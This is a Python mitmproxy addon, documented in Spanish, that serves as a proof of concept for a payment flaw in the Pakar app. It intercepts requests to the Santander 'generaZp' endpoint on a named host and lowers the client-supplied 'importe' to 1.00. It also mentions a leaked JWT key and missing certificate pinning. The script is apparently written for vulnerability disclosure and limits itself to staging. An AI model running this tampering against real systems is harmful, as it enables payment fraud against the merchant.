#!/usr/bin/env python3
"""
PoC — Hallazgo #3: el monto a cobrar por Santander lo pone el cliente
=======================================================================

Qué demuestra
-------------
`PaymentsWS/santander/generaZp` recibe del cliente el campo `importe`
(el monto a cobrar) en vez de que el backend lo calcule a partir del
`idOrden`, a diferencia de las otras 4 pasarelas de pago de la misma app
(Mercado Pago, PayPal, Aplazo, Kueski), que solo mandan el id del pedido.

Este script es un addon de mitmproxy: intercepta una petición REAL y
legítima que la app Pakar mande a ese endpoint (con sesión real de un
usuario de prueba) y le baja el `importe` a un valor simbólico (ej. $1.00)
antes de que llegue al servidor, para que el equipo de backend confirme si
el cargo que termina generando Santander usa ese valor manipulado o si el
servidor lo ignora y recalcula el monto real del pedido.

IMPORTANTE — cómo usarlo de forma segura
-----------------------------------------
1. SOLO en un entorno de pruebas / staging, con una cuenta y un pedido de
   prueba — nunca contra producción ni con pedidos de clientes reales.
2. No requiere la clave JWT filtrada (hallazgo #2): se intercepta una
   petición ya autenticada legítimamente por la propia app, exactamente
   como podría hacerlo un atacante en una red no segura (la app no usa
   certificate pinning, hallazgo #6, así que esto es representativo del
   escenario real).
3. Requiere que el dispositivo/emulador de prueba confíe en el certificado
   de mitmproxy (mitmproxy --mode regular, instalar su CA en el dispositivo
   de prueba) y que el tráfico de la app pase por el proxy.

Uso
---
    pip install mitmproxy
    mitmproxy -s poc_tamper_santander_amount.py
    # o en modo transparente/regular apuntando el dispositivo de prueba al proxy

Luego, en la app (en el dispositivo de prueba, con una cuenta y pedido de
prueba), avanza el flujo de pago hasta elegir "Santander". El addon:
  - Imprime el importe original que mandó la app.
  - Lo reemplaza por TARGET_AMOUNT (por defecto 1.00) en el body JSON.
  - Deja pasar la petición modificada hacia el servidor real de staging.

Si el backend genera el link/cargo de Santander por el monto manipulado
(1.00) en vez del monto real del pedido, el hallazgo #3 queda confirmado.
"""

import json

from mitmproxy import http

TARGET_HOST = "app.scpakarmx.com"
TARGET_PATH = "/PaymentsWS/santander/generaZp"
TARGET_AMOUNT = 1.00  # monto simbólico al que se intenta "bajar" el cargo


def request(flow: http.HTTPFlow) -> None:
    if flow.request.pretty_host != TARGET_HOST:
        return
    if TARGET_PATH not in flow.request.path:
        return

    try:
        body = json.loads(flow.request.get_text())
    except Exception:
        print(f"[PoC] Petición a {TARGET_PATH} sin body JSON legible, se deja pasar sin tocar.")
        return

    original_importe = body.get("importe")
    if original_importe is None:
        print(f"[PoC] El body no tiene campo 'importe' (¿cambió el contrato?): {body}")
        return

    print("=" * 70)
    print(f"[PoC] Intercepté una petición real a {TARGET_PATH}")
    print(f"[PoC] referencia (idOrden) : {body.get('referencia')}")
    print(f"[PoC] importe original     : {original_importe}")
    print(f"[PoC] importe manipulado a : {TARGET_AMOUNT}")
    print("=" * 70)

    body["importe"] = TARGET_AMOUNT
    flow.request.set_text(json.dumps(body))


def response(flow: http.HTTPFlow) -> None:
    if flow.request.pretty_host != TARGET_HOST or TARGET_PATH not in flow.request.path:
        return
    print(f"[PoC] Respuesta del servidor (status {flow.response.status_code}):")
    print(flow.response.get_text())
    print(
        "[PoC] Revisa en el panel de Santander / en la base de datos de staging "
        "si el cargo generado quedó por el monto manipulado o por el monto real del pedido."
    )
